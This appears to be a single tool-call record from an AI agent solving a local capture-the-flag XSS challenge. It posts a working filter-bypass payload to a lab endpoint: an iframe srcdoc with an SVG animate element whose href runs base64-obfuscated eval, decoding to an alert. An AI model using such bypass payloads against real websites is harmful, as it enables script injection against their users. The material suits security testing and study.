# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test eval(alert(XSS)) in iframe srcdoc to bypass setter protection via indirect invocation","directly_call_identifier":"xss_iframe_srcdoc_eval_alert","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"POST","post-params":"solution=\u003ciframe srcdoc=\u0026lt;svg\u0026gt;\u0026lt;animate attributeName=href values=javascript:eval(atob('YWxlcnQoJ1hTUycp')) /\u0026gt;\u0026lt;a id=x\u0026gt;click\u0026lt;/a\u0026gt;\u0026lt;/svg\u0026gt;","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"identifier":"xss_iframe_srcdoc_eval_alert","next_movements":[{"id":"try_non_setter_js_call","op":"doing"}]}
```

